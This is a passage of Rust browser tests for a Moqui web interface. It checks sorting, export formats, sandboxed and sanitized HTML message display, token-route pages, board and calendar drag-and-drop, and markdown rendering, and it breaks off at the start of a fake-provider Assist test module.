    // sort by the description, descending
    browser.click(
        "the sort of the description",
        "document.querySelector('#EnumList_table thead a[href*=\"orderByField=-description\"]')",
    );
    browser.wait_event("Page.loadEventFired", WAIT);
    browser.wait_for(
        "sorted",
        "location.search.indexOf('orderByField=-description') >= 0",
        WAIT,
    );
    let descriptions = browser.eval(
        "Array.from(document.querySelectorAll('#EnumList_table tbody tr')).map((tr) => tr.children[1].innerText.trim())",
    );
    let descriptions: Vec<String> = descriptions
        .as_array()
        .unwrap()
        .iter()
        .map(|text| text.as_str().unwrap().to_string())
        .collect();
    // the database collation orders, so the check is the ends of the page: in a collation that folds case, or in byte
    // order (a C collation, which puts every lowercase word after the capitalized ones)
    assert_eq!(descriptions.len(), 20);
    assert!(
        descriptions[0].to_lowercase() > descriptions[19].to_lowercase() || descriptions[0] > descriptions[19],
        "{descriptions:?}"
    );
    assert_clean(browser, "the widgets after paging and sorting");
}

/// `html-print` has no client, and `text`, `csv` and `xml` come back to a page's fetch with their types.
fn print_and_text_modes(browser: &mut Browser, base: &str) {
    let page = format!("{base}{FIXTURE}.html-print?artifactGroupId=SYSTEM_APP");
    browser.navigate(&page);
    assert_eq!(browser.eval("typeof window.moqui"), "undefined");
    assert_eq!(browser.eval("document.scripts.length"), 0);
    assert_eq!(browser.eval("document.querySelectorAll('table.form-list').length"), 3);
    let text = browser.eval("document.body.innerText");
    assert!(
        text.as_str().unwrap().contains("Always Allow (overrides Deny)"),
        "{text}"
    );
    assert_clean(browser, &page);

    for (mode, content_type, wanted) in [
        ("text", "text/plain;charset=UTF-8", "Artifact Group ID"),
        (
            "csv",
            "text/csv;charset=UTF-8",
            "Artifact Type,Artifact Name,Name Is Pattern",
        ),
        (
            "xml",
            "text/xml;charset=UTF-8",
            "<ArtifactAuthzListEntry artifactAuthzId=\"SYSTEM_APP_ADMIN\"",
        ),
    ] {
        let answer = browser.eval(&format!(
            "fetch('{FIXTURE}.{mode}?artifactGroupId=SYSTEM_APP').then((r) => r.text().then((body) => ({{status: r.status, type: r.headers.get('content-type'), body}})))"
        ));
        assert_eq!(answer["status"], 200, "{mode}: {answer}");
        assert_eq!(answer["type"], content_type, "{mode}");
        assert!(answer["body"].as_str().unwrap().contains(wanted), "{mode}: {answer}");
    }
    let parsed = browser.eval(&format!(
        "fetch('{FIXTURE}.xml?artifactGroupId=SYSTEM_APP').then((r) => r.text()).then((t) => {{ const d = new DOMParser().parseFromString(t, 'text/xml'); \
         return d.querySelector('parsererror') ? 'error' : d.querySelectorAll('ArtifactAuthzListEntry').length; }})"
    ));
    assert_eq!(parsed, 2, "the xml mode parses as XML");
    assert_clean(browser, "the text modes");
}

/// m-html-view on the gallery Message screen (IronStone design-drawers-commons §12 reading pane): the designed message is
/// cleaned into a frame sandboxed without scripts, so its script, its onerror handler and its javascript: link do not run and
/// its form is gone; its remote image and tracking pixel are not fetched (no request at all) until Show images, and its cid:
/// image is the host's file as a data: URL; its links open in a new window without the opener; the reply history opens from
/// its "..." with a real click in the frame; and the frame is as tall as its content before and after. The plain message is
/// escaped, with its links and its quoted reply collapsed, and follows dark mode while the designed one stays a light card.
#[test]
fn the_html_view_cleans_sandboxes_and_sizes_a_message_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start("browser-htmlview");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.call(
        "Emulation.setDeviceMetricsOverride",
        serde_json::json!({"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": false}),
    );
    browser.navigate(&format!("{base}/qapps/gallery/Message"));
    let frame = |id: &str| format!("document.querySelector('#{id} iframe')");
    let doc = |id: &str| format!("{}.contentDocument", frame(id));
    let fits = |id: &str| {
        format!(
            "(() => {{ const f = {}; const d = f && f.contentDocument; const r = d && d.getElementById('m-hv-root'); \
             return !!r && f.offsetHeight > 30 && Math.abs(f.offsetHeight - Math.max(Math.ceil(r.getBoundingClientRect().height), 16)) <= 1; }})()",
            frame(id)
        )
    };
    browser.wait_for(
        "the designed message in its frame",
        &format!(
            "document.querySelector('#DesignedMessage').dataset.state === 'ready' && !!{d} && !!{d}.querySelector('.m-hv-blocked') && {fits}",
            d = doc("DesignedMessage"),
            fits = fits("DesignedMessage")
        ),
        WAIT,
    );
    browser.wait_for("the plain message in its frame", &fits("PlainMessage"), WAIT);
    // nothing of the message ran or reached the network
    browser.pump(Duration::from_millis(1500));
    assert_eq!(browser.eval("window.__htmlViewRan === undefined"), true);
    assert_eq!(
        browser.eval(&format!("{}.getAttribute('sandbox')", frame("DesignedMessage"))),
        "allow-same-origin allow-popups allow-popups-to-escape-sandbox"
    );
    let cleaned = browser.eval(&format!(
        "(() => {{ const d = {}; return {{ scripts: d.querySelectorAll('script').length, handlers: d.querySelectorAll('[onerror]').length, \
         forms: d.querySelectorAll('form, input, button').length, remote: d.querySelectorAll('img[src^=\"http\"]').length, \
         blocked: d.querySelectorAll('.m-hv-blocked[title=\"Image hidden\"]').length, cid: d.querySelectorAll('img[src^=\"data:image/png\"]').length, \
         bad: d.querySelectorAll('a[href^=\"javascript\"]').length, good: (d.querySelector('a[href=\"https://moqui.org/\"]') || {{}}).rel, \
         target: (d.querySelector('a[href=\"https://moqui.org/\"]') || {{}}).target, fixed: d.querySelectorAll('[style*=\"fixed\"]').length, \
         quote: !!d.querySelector('details.m-hv-quote:not([open]) > summary.m-hv-more'), \
         policy: d.querySelector('meta[http-equiv=\"Content-Security-Policy\"]').content, \
         fetched: {}.contentWindow.performance.getEntriesByType('resource').map((entry) => entry.name).filter((name) => name.indexOf('MoquiLogo') >= 0) }}; }})()",
        doc("DesignedMessage"),
        frame("DesignedMessage")
    ));
    assert_eq!(cleaned["scripts"], 0, "{cleaned}");
    assert_eq!(cleaned["handlers"], 0, "{cleaned}");
    assert_eq!(cleaned["forms"], 0, "{cleaned}");
    assert_eq!(cleaned["remote"], 0, "{cleaned}");
    assert_eq!(
        cleaned["blocked"], 1,
        "the remote picture is a placeholder, the pixel is gone: {cleaned}"
    );
    assert_eq!(cleaned["cid"], 1, "the cid: image from the host's file: {cleaned}");
    assert_eq!(cleaned["bad"], 0, "{cleaned}");
    assert_eq!(cleaned["good"], "noopener noreferrer", "{cleaned}");
    assert_eq!(cleaned["target"], "_blank", "{cleaned}");
    assert_eq!(cleaned["fixed"], 0, "{cleaned}");
    assert_eq!(cleaned["quote"], true, "{cleaned}");
    assert!(
        cleaned["policy"].as_str().unwrap().contains("img-src data:;"),
        "{cleaned}"
    );
    assert_eq!(
        cleaned["fetched"],
        serde_json::json!([]),
        "no remote image was requested: {cleaned}"
    );
    assert_eq!(
        browser.eval("document.querySelector('#DesignedMessage').dataset.blocked"),
        "2",
        "the picture and the banner's background"
    );
    assert_clean(&mut browser, "the designed message");

    // the reply history opens with a click in the frame, and the frame grows to it
    let closed = browser
        .eval(&format!("{}.offsetHeight", frame("DesignedMessage")))
        .as_f64()
        .unwrap();
    let point = browser.eval(&format!(
        "(() => {{ const f = {}; f.scrollIntoView({{block: 'center'}}); const s = f.contentDocument.querySelector('summary.m-hv-more'); \
         const a = f.getBoundingClientRect(), b = s.getBoundingClientRect(); return [a.left + b.left + b.width / 2, a.top + b.top + b.height / 2]; }})()",
        frame("DesignedMessage")
    ));
    let (x, y) = (point[0].as_f64().unwrap(), point[1].as_f64().unwrap());
    for kind in ["mouseMoved", "mousePressed", "mouseReleased"] {
        browser.call(
            "Input.dispatchMouseEvent",
            serde_json::json!({"type": kind, "x": x, "y": y, "button": "left", "buttons": if kind == "mousePressed" { 1 } else { 0 }, "clickCount": 1}),
        );
    }
    let height = format!("{}.offsetHeight", frame("DesignedMessage"));
    browser.wait_for(
        "the reply history open and the frame grown to it",
        &format!(
            "!!{}.querySelector('details.m-hv-quote[open]') && {height} > {closed} + 20 && {}",
            doc("DesignedMessage"),
            fits("DesignedMessage")
        ),
        WAIT,
    );
    assert_eq!(browser.eval("window.__htmlViewRan === undefined"), true);

    // Show images: the remote picture loads, the bar is gone, the pixel and the banner's background too
    browser.click(
        "Show images",
        "document.querySelector('#DesignedMessage .m-html-view-show')",
    );
    browser.wait_for(
        "the remote picture loaded",
        &format!(
            "(() => {{ const img = {}.getElementById('remotePicture'); return !!img && img.complete && img.naturalWidth > 0; }})() \
             && !document.querySelector('#DesignedMessage .m-html-view-images') && {}",
            doc("DesignedMessage"),
            fits("DesignedMessage")
        ),
        WAIT,
    );
    assert!(browser
        .eval(&format!(
            "{}.querySelector('meta[http-equiv=\"Content-Security-Policy\"]').content",
            doc("DesignedMessage")
        ))
        .as_str()
        .unwrap()
        .contains("img-src data: https: http:"));
    assert_eq!(browser.eval("window.__htmlViewRan === undefined"), true);
    assert_clean(&mut browser, "the images shown");

    // the plain message: escaped, its links, its quote collapsed
    let plain = browser.eval(&format!(
        "(() => {{ const d = {}; return {{ bold: d.querySelectorAll('b').length, text: d.querySelector('.m-hv-plain').textContent, \
         links: Array.from(d.querySelectorAll('a')).map((a) => a.href), quote: !!d.querySelector('details.m-hv-quote > summary') }}; }})()",
        doc("PlainMessage")
    ));
    assert_eq!(plain["bold"], 0, "{plain}");
    assert!(
        plain["text"].as_str().unwrap().contains("Use <b>plain</b> words"),
        "{plain}"
    );
    assert_eq!(
        plain["links"],
        serde_json::json!([
            "https://moqui.org/docs",
            "mailto:ada@example.com",
            "mailto:bob@example.com"
        ]),
        "{plain}"
    );
    assert_eq!(plain["quote"], true, "{plain}");

    // dark mode: the plain message follows it, the designed one stays a light card
    browser.eval("moqui.webrootVue.$q.dark.set(true), true");
    browser.wait_for(
        "the plain message in dark mode",
        &format!(
            "(() => {{ const d = {}; return !!d && !!d.body && getComputedStyle(d.body).color === 'rgb(227, 227, 227)'; }})() && {}",
            doc("PlainMessage"),
            fits("PlainMessage")
        ),
        WAIT,
    );
    browser.wait_for(
        "the designed message a light card",
        &format!(
            "{}.classList.contains('m-html-view-card') && (() => {{ const d = {}; return !!d && !!d.documentElement && \
             getComputedStyle(d.documentElement).backgroundColor === 'rgb(255, 255, 255)'; }})()",
            frame("DesignedMessage"),
            doc("DesignedMessage")
        ),
        WAIT,
    );
    assert_clean(&mut browser, "dark mode");

    if let Some(dir) = std::env::var_os("MOQUI_SHELL_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::Path::new(&dir);
        std::fs::create_dir_all(dir).unwrap();
        for (width, height) in [(1280, 900), (390, 844)] {
            browser.call(
                "Emulation.setDeviceMetricsOverride",
                serde_json::json!({"width": width, "height": height, "deviceScaleFactor": 1, "mobile": width < 600}),
            );
            for dark in [false, true] {
                browser.eval(&format!(
                    "moqui.webrootVue.$q.dark.set({dark}), window.scrollTo(0, 0), true"
                ));
                browser.wait_for("the frames sized", &fits("DesignedMessage"), WAIT);
                browser.pump(Duration::from_millis(800));
                let shot = browser.call(
                    "Page.captureScreenshot",
                    serde_json::json!({"format": "png", "captureBeyondViewport": true}),
                );
                let bytes = base64::engine::general_purpose::STANDARD
                    .decode(shot["data"].as_str().unwrap())
                    .unwrap();
                let mode = if dark { "dark" } else { "light" };
                std::fs::write(dir.join(format!("html-view-{mode}-{width}.png")), bytes).unwrap();
            }
        }
    }
}

/// The public shell of a token route in Chromium: the page mounts the route's screen with the m-* components, with no
/// session user, no /qapps header or drawers, and a clean console.
#[test]
fn a_token_route_page_mounts_its_screen_in_the_public_shell() {
    if !crate::common::own_process() {
        return;
    }
    let gate = common::start_token_route("browser-token");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    browser.navigate(&format!("{base}/tk/{}", common::LINK_TOKEN));
    browser.wait_for(
        "the shared screen in the public shell",
        "(() => { const root = document.getElementById('public-root'); \
         return !!root && root.style.display !== 'none' && root.innerText.includes('For the gate') \
         && root.innerText.includes('Shared by John Doe'); })()",
        WAIT,
    );
    let shell: serde_json::Value = browser.eval(
        "(() => ({ header: !!document.querySelector('.q-header'), drawer: !!document.querySelector('.q-drawer'), \
         apps: !!document.getElementById('apps-root'), box: !!document.querySelector('#public-root .q-card, #public-root .q-expansion-item, #public-root [class*=\"m-container-box\"], #public-root .q-item') }))()",
    );
    assert_eq!(shell["header"], false, "{shell}");
    assert_eq!(shell["drawer"], false, "{shell}");
    assert_eq!(shell["apps"], false, "{shell}");
    assert_clean(&mut browser, "/tk");
    // a bad token: the short page, no shell
    browser.navigate(&format!("{base}/tk/NoSuchToken0000000000"));
    browser.wait_for(
        "the expired page",
        "document.body && document.body.innerText.includes('This link has expired or was not found.')",
        WAIT,
    );
}

/// Drag with the mouse from one element to another (each a JavaScript expression of an element), in steps with time between them,
/// so SortableJS's fallback (it polls the element under the pointer) and the calendar's pointer handlers see the moves.
fn drag(browser: &mut Browser, what: &str, from: &str, to: &str) {
    let center = |browser: &mut Browser, element: &str| -> (f64, f64) {
        let rect = browser.eval(&format!(
            "(() => {{ const el = {element}; if (!el) return null; const r = el.getBoundingClientRect(); return [r.left + r.width / 2, r.top + Math.min(r.height / 2, 14)]; }})()"
        ));
        assert!(rect.is_array(), "{what}: no element {element}");
        (rect[0].as_f64().unwrap(), rect[1].as_f64().unwrap())
    };
    let (x0, y0) = center(browser, from);
    let (x1, y1) = center(browser, to);
    let mouse = |browser: &mut Browser, kind: &str, x: f64, y: f64, buttons: i64| {
        browser.call(
            "Input.dispatchMouseEvent",
            serde_json::json!({"type": kind, "x": x, "y": y, "button": "left", "buttons": buttons, "clickCount": 1}),
        );
    };
    mouse(browser, "mouseMoved", x0, y0, 0);
    mouse(browser, "mousePressed", x0, y0, 1);
    browser.pump(Duration::from_millis(80));
    for step in 1..=12 {
        let part = f64::from(step) / 12.0;
        mouse(browser, "mouseMoved", x0 + (x1 - x0) * part, y0 + (y1 - y0) * part, 1);
        browser.pump(Duration::from_millis(60));
    }
    browser.pump(Duration::from_millis(150));
    mouse(browser, "mouseReleased", x1, y1, 0);
    browser.pump(Duration::from_millis(250));
}

/// The Views screen's board and its calendar in each mode, light and dark, 1280 and 390 px wide, as PNGs in `dir`.
fn views_shots(browser: &mut Browser, base: &str, dir: &std::path::Path) {
    use base64::Engine as _;
    std::fs::create_dir_all(dir).unwrap();
    let save = |browser: &mut Browser, name: &str| {
        browser.pump(Duration::from_millis(600));
        let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(shot["data"].as_str().unwrap())
            .unwrap();
        std::fs::write(dir.join(name), bytes).unwrap();
    };
    for (width, height) in [(1280, 900), (390, 844)] {
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": width, "height": height, "deviceScaleFactor": 1, "mobile": width < 600}),
        );
        for dark in [false, true] {
            let mode = if dark { "dark" } else { "light" };
            for (view, cal_mode) in [
                ("board", ""),
                ("calendar", "month"),
                ("calendar", "week"),
                ("calendar", "day"),
                ("calendar", "list"),
            ] {
                if width < 600 && (cal_mode == "month" || cal_mode == "week") {
                    continue;
                }
                browser.navigate(&format!("{base}/qapps/gallery/Views?view={view}"));
                browser.eval(&format!(
                    "sessionStorage.setItem('moqui.LIST_VIEW_/gallery/Views#ExampleList_cal', JSON.stringify({{mode: '{}', anchor: 20746}})), true",
                    if cal_mode.is_empty() { "month" } else { cal_mode }
                ));
                browser.navigate(&format!("{base}/qapps/gallery/Views?view={view}"));
                browser.wait_for(
                    "the view",
                    &format!("!!document.querySelector('#ExampleList_views[data-view={view}]')"),
                    WAIT,
                );
                browser.eval(&format!("moqui.webrootVue.$q.dark.set({dark}), true"));
                browser.eval("(() => { const el = document.querySelector('#ExampleList_views'); if (el) el.scrollIntoView(); return true; })()");
                let name = if cal_mode.is_empty() {
                    view.to_string()
                } else {
                    format!("{view}-{cal_mode}")
                };
                save(browser, &format!("views-{name}-{mode}-{width}.png"));
            }
        }
    }
    browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
}
/// The statusId and exampleDate of an example, read on the server.
fn example_row(gate: &common::Gate, example_id: &str) -> (String, String) {
    use moqui_lib::object::{to_plain_string, Value};
    let factory = gate.server.factory();
    let ctx = factory.new_context();
    let entered = ctx.enter();
    let authz = ctx.disable_authz();
    let row = factory
        .entity()
        .unwrap()
        .find("moqui.example.Example")
        .unwrap()
        .eq("exampleId", Value::string(example_id))
        .use_cache(false)
        .one()
        .unwrap()
        .unwrap();
    let out = (
        row.get("statusId").map(to_plain_string).unwrap_or_default(),
        row.get("exampleDate").map(to_plain_string).unwrap_or_default(),
    );
    drop(authz);
    drop(entered);
    out
}

/// The list views of the gallery (style-guide §8.2): the Views screen's form-list opens as its board, a column per Example status in
/// the flow's order; a card dragged to the next status posts the board's transition and stays there (the database has the status),
/// a card dragged where the flow does not lead is refused, goes back and the answer's message shows; the calendar's month has the
/// examples on their days, and an event dragged to another day posts the new start and end (the database has it, and a reload
/// shows it there); back to the list, the rows come again from the server.
#[test]
fn the_form_list_board_and_calendar_move_cards_and_events_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start_with_data(
        "browser-views",
        r#"<entity-facade-xml type="seed">
            <moqui.example.Example exampleId="GX_A" exampleName="Gate card A" exampleTypeEnumId="EXT_MADE_UP" statusId="EXST_IN_DESIGN"
                exampleSize="3" exampleDate="1792519200000" exampleEndDate="1792522800000"/>
            <moqui.example.Example exampleId="GX_B" exampleName="Gate card B" exampleTypeEnumId="EXT_REAL_WORLD" statusId="EXST_DEFINED"
                exampleSize="5" exampleDate="1792594800000" exampleEndDate="1792598400000"/>
            <moqui.example.Example exampleId="GX_C" exampleName="Overlapping review" exampleTypeEnumId="EXT_REAL_WORLD" statusId="EXST_APPROVED"
                exampleSize="8" exampleDate="1792521000000" exampleEndDate="1792526400000"/>
            <moqui.example.Example exampleId="GX_D" exampleName="Planning day" exampleTypeEnumId="EXT_INSPIRED" statusId="EXST_IMPLEMENTED"
                exampleSize="13" exampleDate="1792558800000" exampleEndDate="1792645200000" allDay="Y"/>
            <moqui.example.Example exampleId="GX_E" exampleName="Release" exampleTypeEnumId="EXT_CONTRIVED" statusId="EXST_COMPLETE"
                exampleSize="2" exampleDate="1792677600000" exampleEndDate="1792681200000"/>
            <moqui.example.Example exampleId="GX_F" exampleName="Retrospective" exampleTypeEnumId="EXT_MADE_UP" statusId="EXST_IN_DESIGN"
                exampleSize="1" exampleDate="1793030400000" exampleEndDate="1793034000000"/>
        </entity-facade-xml>"#,
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    browser.call(
        "Emulation.setDeviceMetricsOverride",
        serde_json::json!({"width": 1920, "height": 1000, "deviceScaleFactor": 1, "mobile": false}),
    );
    sign_in(&mut browser, &base);
    browser.navigate(&format!("{base}/qapps/gallery/Views"));
    browser.eval(FETCH_SPY);
    let card = |title: &str| {
        format!("Array.from(document.querySelectorAll('#ExampleList_views .m-board-card')).find((el) => el.innerText.indexOf({title:?}) >= 0)")
    };
    let column_of = |title: &str| {
        format!(
            "(() => {{ const el = {}; return el ? el.closest('.m-board-col').dataset.value : null; }})()",
            card(title)
        )
    };
    let cards_of = |status: &str| {
        format!("document.querySelector('#ExampleList_views .m-board-col[data-value={status}] .m-board-cards')")
    };
    browser.wait_for(
        "the board with a column per status",
        "!!document.querySelector('#ExampleList_views[data-view=board] .m-board-col') && document.querySelectorAll('#ExampleList_views .m-board-card').length === 6",
        WAIT,
    );
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('#ExampleList_views .m-board-col')).map((el) => el.dataset.value).join(',')"),
        "EXST_IN_DESIGN,EXST_DEFINED,EXST_APPROVED,EXST_IMPLEMENTED,EXST_TESTED,EXST_COMPLETE,EXST_CANCELLED"
    );
    assert_eq!(
        browser.eval("document.querySelector('#ExampleList_views .m-board-col[data-value=EXST_DEFINED] .m-board-col-label').innerText.trim()"),
        "Defined"
    );
    assert_eq!(browser.eval(&column_of("Gate card B")), "EXST_DEFINED");
    assert_eq!(
        browser.eval("!!document.querySelector('#ExampleList_views .m-list-views-list .form-list-nav-row') && document.querySelector('#ExampleList_views .m-list-views-list .tbody').offsetParent === null"),
        true,
        "the list's nav row stays and its rows are hidden"
    );
    assert_clean(&mut browser, "the board");

    // a card to the next status: the transition posts the key and the new status, and the card stays there
    drag(
        &mut browser,
        "Gate card B to Approved",
        &card("Gate card B"),
        &cards_of("EXST_APPROVED"),
    );
    let moved = fetched(&mut browser, "the status move", "/updateExampleStatus");
    assert_eq!(moved["status"], 200, "{moved}");
    browser.wait_for(
        "the card in Approved",
        &format!("{} === 'EXST_APPROVED'", column_of("Gate card B")),
        WAIT,
    );
    assert_eq!(example_row(&gate, "GX_B").0, "EXST_APPROVED");
    assert_clean(&mut browser, "a card moved");

    // a move the flow does not allow: refused, the card goes back, the message shows
    drag(
        &mut browser,
        "Gate card A to Implemented",
        &card("Gate card A"),
        &cards_of("EXST_IMPLEMENTED"),
    );
    browser.wait_for(
        "the refused move's answer",
        "window.__gate.fetches.filter((f) => f.url.indexOf('/updateExampleStatus') >= 0).length === 2",
        WAIT,
    );
    browser.wait_for(
        "the refusal's message and the card back in In Design",
        &format!(
            "{} === 'EXST_IN_DESIGN' && Array.from(document.querySelectorAll('.q-notification')).some((el) => el.innerText.indexOf('Status change not allowed') >= 0)",
            column_of("Gate card A")
        ),
        WAIT,
    );
    assert_eq!(example_row(&gate, "GX_A").0, "EXST_IN_DESIGN");
    let problems = browser.take_problems();
    assert!(
        problems.iter().all(|problem| {
            let text = format!("{problem:?}");
            text.contains("400") || text.contains("request failed")
        }),
        "only the refusal's answer: {problems:#?}"
    );

    // the calendar: the month with the examples on their days; an event dragged two days later
    browser.click(
        "Calendar",
        "document.querySelector('#ExampleList_views .m-list-views-toggle [data-view=calendar]')",
    );
    let chip = |title: &str| {
        format!("Array.from(document.querySelectorAll('#ExampleList_views .m-cal-month .m-cal-chip')).find((el) => el.innerText.indexOf({title:?}) >= 0)")
    };
    let day_of = |title: &str| {
        format!(
            "(() => {{ const el = {}; return el ? Number(el.closest('[data-day]').dataset.day) : null; }})()",
            chip(title)
        )
    };
    browser.wait_for(
        "the month with the examples",
        &format!(
            "!!document.querySelector('#ExampleList_views[data-view=calendar] .m-cal-month') && !!{}",
            chip("Gate card A")
        ),
        WAIT,
    );
    // 2026-10-20 in US/Central, the user's zone
    assert_eq!(browser.eval(&day_of("Gate card A")), 20746);
    drag(
        &mut browser,
        "Gate card A two days later",
        &chip("Gate card A"),
        "document.querySelector('#ExampleList_views .m-cal-cell[data-day=\"20748\"]')",
    );
    let timed = fetched(&mut browser, "the time move", "/updateExampleTimes");
    assert_eq!(timed["status"], 200, "{timed}");
    browser.wait_for(
        "the event on its new day",
        &format!("{} === 20748", day_of("Gate card A")),
        WAIT,
    );
    assert_eq!(
        example_row(&gate, "GX_A").1,
        "1792692000000",
        "13:00 Central two days later"
    );
    assert_clean(&mut browser, "an event moved");

    // the page again: the calendar is the view kept for the form, and the event is on its new day
    browser.navigate(&format!("{base}/qapps/gallery/Views"));
    browser.wait_for(
        "the calendar again, the event moved",
        &format!(
            "!!document.querySelector('#ExampleList_views[data-view=calendar]') && {} === 20748",
            day_of("Gate card A")
        ),
        WAIT,
    );
    // back to the list
    browser.click(
        "List",
        "document.querySelector('#ExampleList_views .m-list-views-toggle [data-view=list]')",
    );
    browser.wait_for(
        "the list's rows",
        "!!document.querySelector('#ExampleList_views[data-view=list]') && document.querySelector('#ExampleList_views .tbody').offsetParent !== null && document.querySelector('#ExampleList_views .tbody').innerText.indexOf('Gate card B') >= 0",
        WAIT,
    );
    assert_clean(&mut browser, "the list again");

    // range-find: with a page of two rows the calendar still shows the month's examples, asked of the form request for the dates it
    // shows (the find with the range added and no paging), while the list keeps its page of two
    browser.navigate(&format!("{base}/qapps/gallery/Views?pageSize=2&view=calendar"));
    browser.wait_for(
        "the month with an example beyond the list's page",
        &format!(
            "!!document.querySelector('#ExampleList_views[data-view=calendar] .m-cal-month') && !!{} && !!{}",
            chip("Retrospective"),
            chip("Release")
        ),
        WAIT,
    );
    assert_eq!(
        browser.eval("document.querySelectorAll('#ExampleList_views .m-list-views-list .tbody .tr').length"),
        2,
        "the list keeps its page"
    );
    // the next month asks again, for its own dates
    browser.eval(FETCH_SPY);
    browser.click(
        "the next month",
        "document.querySelector('#ExampleList_views .m-cal-next')",
    );
    let asked = fetched(&mut browser, "the next month's rows", "/actions/ExampleList");
    assert_eq!(asked["status"], 200, "{asked}");
    let asked_url = asked["url"].as_str().unwrap_or_default().to_string();
    assert!(
        asked_url.contains("pageNoLimit=true")
            && asked_url.contains("exampleDate_")
            && !asked_url.contains("pageSize="),
        "{asked_url}"
    );
    assert_clean(&mut browser, "the calendar's range");

    // the markdown-view of the Widgets screen: Marked and DOMPurify load, the heading has its id, a table its container, a link to
    // another site opens in a new tab with noopener, and an app link (from the base path) goes through the shell
    browser.navigate(&format!("{base}/qapps/gallery/Widgets"));
    browser.wait_for(
        "the markdown rendered",
        "!!document.querySelector('#WidgetMarkdown h2#md-markdown-view')",
        WAIT,
    );
    assert_eq!(
        browser.eval("(() => { const md = document.getElementById('WidgetMarkdown'); return [!!md.querySelector('.m-md-table table.q-table'), \
            !!md.querySelector('a[href=\"https://moqui.org\"][target=_blank][rel=\"noopener noreferrer\"]'), !!md.querySelector('pre code'), \
            !!md.querySelector('a[data-md-link][href=\"/qapps/gallery/List\"]')].join(','); })()"),
        "true,true,true,true"
    );
    // a table narrower than the text: its container (and the container's border) is as wide as the table, not the text
    assert_eq!(
        browser.eval("(() => { const md = document.getElementById('WidgetMarkdown'); const box = md.querySelector('.m-md-table'); \
            const table = box.querySelector('table'); const boxWidth = box.getBoundingClientRect().width; \
            return [Math.abs(boxWidth - table.getBoundingClientRect().width) <= 3, boxWidth < md.getBoundingClientRect().width - 40].join(','); })()"),
        "true,true"
    );
    browser.click(
        "the app link",
        "document.querySelector('#WidgetMarkdown a[data-md-link]')",
    );
    browser.wait_for(
        "the List screen through the shell",
        "location.pathname === '/qapps/gallery/List' && !!document.querySelector('.q-table')",
        WAIT,
    );
    assert_clean(&mut browser, "the markdown view");

    if let Some(dir) = std::env::var_os("MOQUI_SHELL_SHOTS") {
        views_shots(&mut browser, &base, std::path::Path::new(&dir));
        assert_clean(&mut browser, "the views in each mode, light and dark");
    }
}

/// The Assist drawer (docs/ai/Assist.md "The drawer"; plans/archive/LLM-A2A-Assist.md 13.5) driven as a user would, against the scripted fake
/// provider: a run streams into the thread, a reload re-attaches to it, a page of the build without the compiler runs it, a gallery
/// hand-off reports the refused save and then the saved one, the user's own navigation wins over the agent's, only the tab that
/// owns follow follows, and an approval executes while a second tab sees it.
#[cfg(all(feature = "llm", feature = "tui"))]
mod assist {
    use std::time::Duration;

    use moqui_lib::object::{to_plain_string, Value};
    use moqui_llm::provider::fake::{self, Reply, Step};
    use serde_json::json;

    use super::common::cdp::Browser;
    use super::common::{start_with_conf_files, Gate};
    use super::{assert_clean, by_text, key_chord, sign_in, FETCH_SPY, WAIT};

    const ENDPOINT: &str = "gate-assist";

    /// The fake endpoint for the assist feature, a record the fixture screen edits, and the fixture screens for ADMIN.
    const DATA: &str = r#"<entity-facade-xml type="seed">
        <moqui.llm.LlmEndpoint llmEndpointId="gate-assist" protocol="fake" description="Gate assist fake" isLocal="Y"/>
        <moqui.llm.LlmModel modelId="gate-assist-fast" llmEndpointId="gate-assist" providerModel="fake-fast" tier="fast" contextWindow="32768"/>
        <moqui.llm.LlmFeatureBinding featureId="assist" modelId="gate-assist-fast" reasoningLevel="none"/>
        <moqui.basic.EnumerationType enumTypeId="AST_GATE" description="Before"/>
        <moqui.security.ArtifactGroup artifactGroupId="ASSIST_GATE" description="Assist gate screens"/>
        <moqui.security.ArtifactGroupMember artifactGroupId="ASSIST_GATE" artifactName="component://assistgate/.*"
            nameIsPattern="Y" artifactTypeEnumId="AT_XML_SCREEN" inheritAuthz="Y"/>
        <moqui.security.ArtifactGroupMember artifactGroupId="ASSIST_GATE" artifactName="component://assistgate/.*"
            nameIsPattern="Y" artifactTypeEnumId="AT_XML_SCREEN_TRANS" inheritAuthz="Y"/>
        <moqui.security.ArtifactGroupMember artifactGroupId="ASSIST_GATE" artifactName=".*EnumerationType"
            nameIsPattern="Y" artifactTypeEnumId="AT_SERVICE"/>
        <moqui.security.ArtifactAuthz artifactAuthzId="ASSIST_GATE_ADMIN" userGroupId="ADMIN" artifactGroupId="ASSIST_GATE"
            authzTypeEnumId="AUTHZT_ALWAYS" authzActionEnumId="AUTHZA_ALL"/>
    </entity-facade-xml>"#;

    /// The fixture component, mounted under the apps root by its own conf: Edit saves the record's description through a service; Slow takes a few seconds to render, so the
    /// user can move while the agent's command runs.
    const FILES: &[(&str, &str)] = &[
        (
            "components/addon/assistgate/component.xml",
            r#"<component name="assistgate"/>"#,
        ),
        (
            "components/addon/assistgate/MoquiConf.xml",
            r#"<moqui-conf><screen-facade><screen location="component://webroot/screen/webroot/apps.xml">
    <subscreens-item name="assistgate" menu-title="Assist Gate" menu-include="false" location="component://assistgate/screen/AssistGate.xml"/>
</screen></screen-facade></moqui-conf>"#,
        ),
        (
            "components/addon/assistgate/screen/AssistGate.xml",
            r#"<screen require-authentication="true" default-menu-title="Assist Gate">
    <subscreens default-item="Edit">
        <subscreens-item name="Edit" location="component://assistgate/screen/AssistGate/Edit.xml"/>
        <subscreens-item name="Slow" location="component://assistgate/screen/AssistGate/Slow.xml"/>
    </subscreens>
    <widgets><subscreens-active/></widgets>
</screen>"#,
        ),
        (
            "components/addon/assistgate/screen/AssistGate/Edit.xml",
            r#"<screen require-authentication="true" default-menu-title="Edit">
    <transition name="updateEnumType"><service-call name="update#moqui.basic.EnumerationType"/>
        <default-response url="."/></transition>
